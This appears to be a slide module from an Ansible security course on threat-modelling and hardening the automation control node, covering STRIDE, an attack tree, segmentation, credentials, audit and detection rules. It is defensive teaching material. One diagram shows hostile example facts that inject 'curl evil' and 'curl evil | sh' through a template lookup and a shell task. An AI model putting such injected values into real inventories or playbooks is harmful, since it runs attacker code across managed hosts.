---
id: M18
title: Threat model and controller hardening
goal: Treat the control node as a tier-0 asset.
duration: 60
lab: L18
core_version: "2.22"
---

# Why the control node is tier 0

<!-- talk -->

- It opens a root session on every host, with software that people expect to see there
- One changed line in a repository becomes a command on the whole fleet in minutes
- It holds SSH keys, vault passwords, cloud tokens, and the full map of the network

> **Remember:** the security of the fleet cannot be better than the security of its control node, of its repository, and of its CI system.

---

# Assets

| Asset | Loss of confidentiality | Loss of integrity |
|---|---|---|
| Credentials | Access to the fleet | Lock-out |
| Repository | Map of the infrastructure | **Code execution on every host** |
| Inventory | List of targets | Changes sent to the wrong host |
| Fact cache, logs, artifacts | Secrets in clear text | False evidence |
| Execution environment image | Little | Code execution on the control node |

---

# Data flow and trust boundaries

<!-- talk -->

```mermaid
flowchart LR
  dev[Developer] -->|push, review| git[(Git)]
  gal[(Galaxy, PyPI,<br/>registries)] -->|collections, images| ci
  git -->|playbooks| ci[Control node or CI runner]
  sm[(Secrets manager)] -->|short-lived credentials| ci
  ci -->|payload, often as root| t[Managed nodes]
  t -->|facts, results| ci
  ci -->|events| siem[(SIEM)]
  subgraph tb1[Boundary: Internet]
    gal
  end
  subgraph tb2[Boundary: automation zone]
    ci
    sm
  end
  subgraph tb3[Boundary: fleet]
    t
  end
  classDef bad fill:#fbeeed,stroke:#a3261f
  class gal,t bad
```

*D18.1. Data flow with trust boundaries. Which arrows carry data from a less trusted zone?*

<!-- notes: Two arrows deserve attention. Content from the Internet becomes code on the control node. Results from the managed nodes come from machines that an attacker may control. The red boxes are the sources that you must not trust. -->

---

# STRIDE

| Threat | Example | Main control |
|---|---|---|
| **S**poofing | A false host answers at a known address | Host certificates, host key checking |
| **T**ampering | A role changed on a branch without review | Protected branch, signed content |
| **R**epudiation | A shared `ansible` account, no trace | Personal identity in CI, central logs |
| **I**nformation disclosure | Secrets in artifacts, `-vvv` logs | Masking, short retention |
| **D**enial of service | A wrong pattern restarts all databases | `serial`, `max_fail_percentage` |
| **E**levation of privilege | A developer edits a file that runs as root | Review by the owner of the target |

---

# Attack tree

```mermaid
flowchart LR
  goal[Root on the fleet] --> a[Change the content]
  goal --> b[Steal credentials]
  goal --> c[Attack the engine from a target]
  a --> a1[Merge without review]
  a --> a2[Poisoned dependency<br/>Galaxy, PyPI, image]
  a --> a3[Local ansible.cfg<br/>or library/ directory]
  b --> b1[CI variable read<br/>from a merge request]
  b --> b2[Agent forwarding<br/>on a shared bastion]
  b --> b3[Vault file, offline<br/>brute force]
  c --> c1[Template injection<br/>through facts]
  c --> c2[Shell injection:<br/>fact in a shell task]
```

*D18.2. Attack tree. Which leaf is the cheapest in your organization?*

---

# Arbitrary code by design

These files run code on the control node, even with `--check` or `--syntax-check`:

| File | How |
|---|---|
| `ansible.cfg` | Plugin paths, `vault_password_file` that is executable |
| `library/`, `*_plugins/` next to a playbook | Loaded automatically |
| Inventory file with the executable bit | Run as a script |
| Any template | `lookup('ansible.builtin.pipe', ...)` |
| `ansible-galaxy role install` | Runs `git` with data from the role |

> **Security:** never run `ansible-playbook`, `ansible-inventory`, or `ansible-lint` on an unreviewed repository outside a sandbox.

---

# A hostile managed node

```mermaid
sequenceDiagram
  autonumber
  participant H as Compromised host
  participant C as Control node
  participant O as Other hosts
  C->>H: gather facts
  H-->>C: hostname = "{{ lookup('pipe', 'curl evil') }}"
  Note over C: untrusted string: not rendered
  H-->>C: hostname = "x #59; curl evil | sh"
  Note over C: safe in a template, dangerous in shell
  C->>O: shell: "register {{ hostname }}"
  Note over C,O: the injected command runs on another host
  Note over C: mitigation: argv, quote, assert on a pattern
```

*D18.3. Malicious fact attempt. How can one compromised host attack the others?*

<!-- notes: The first attempt fails since ansible-core 2.19. The second one still works if a playbook puts a fact in a shell command, a file name, or a SQL query. Validate facts that cross from one host to another, with an assertion on a strict pattern. -->

---

# Harden the control node

- Dedicated host or ephemeral runner: no mail, no browser, no other service
- Outgoing traffic: SSH to the fleet, HTTPS to internal mirrors only. **No direct Internet**
- Access: personal accounts, multi-factor authentication, no shared shell
- Disk encryption, minimal packages, automatic security updates
- `/home` of the automation account: mode 0700; no secret in shell history
- Patch `ansible-core` quickly: five security fixes were published in 2026 for `ansible-galaxy` and the `git` module

---

# Network segmentation

- A **management zone** for the control nodes and runners, separate from the office network and from production traffic
- The targets accept SSH from the bastion of their zone only. Production does not accept the runner of the test environment
- The control node opens connections. Nothing connects **to** it, except the bastion for administrators
- Industrial networks: one execution node inside each zone, and one controlled conduit (IEC 62443)
- Outgoing traffic of the targets: closed by default. A payload that calls home then fails, and leaves a trace

---

# Credentials

| Do | Do not |
|---|---|
| One account for each environment | One key for everything |
| SSH certificates valid for minutes | A key without a passphrase from 2019 |
| `from="10.0.5.0/28"` on the automation principal | Access from any address |
| Break-glass account, sealed and monitored | Root password in the wiki |
| Rotation that a pipeline runs | Rotation "every year" |

---

# Audit: who, what, where, which commit

| Question | Source |
|---|---|
| Who started the run? | Identity in the CI system, not the Unix account |
| Which code? | Commit SHA, image digest |
| Which hosts, which changes? | Callback events (M14) |
| What happened on the host? | `auditd`, sudo log, journal |

The `systemd` journal of each target already contains one line for each module: `ansible-ansible.legacy.copy: Invoked with dest=...`. Forward it to the SIEM: it also shows modules that someone runs **outside** your pipeline.

---

# Detect abuse

- SSH login of the automation account from an address that is not the control node
- `python3` started by `sudo` from a directory `ansible-tmp-*` outside a change window
- Module invocations in the journal without a matching pipeline run
- `ansible_connection=local` in an inventory change
- New file in `library/` or `callback_plugins/`, new entry in `requirements.yml`

```text
-w /etc/sudoers.d/ -p wa -k sudoers
-a always,exit -F arch=b64 -S execve -F auid=1500 -F euid=0 -k automation
```

---

# MITRE ATT&CK mapping

| Technique | With an automation tool |
|---|---|
| T1072 Software Deployment Tools | Run commands on the fleet through the control node |
| T1552.001 Credentials In Files | Unencrypted `group_vars`, vault password on disk |
| T1195 Supply Chain Compromise | Malicious role or collection |
| T1021.004 Remote Services: SSH | Reuse of the automation key |
| T1070 Indicator Removal | A playbook that clears logs |
| T1078 Valid Accounts | Stolen CI identity |

Give this table to the SOC: the traffic of an attacker who uses your control node looks normal.

> **Lab L18.** Audit a deliberately weak automation repository, and rank the findings.
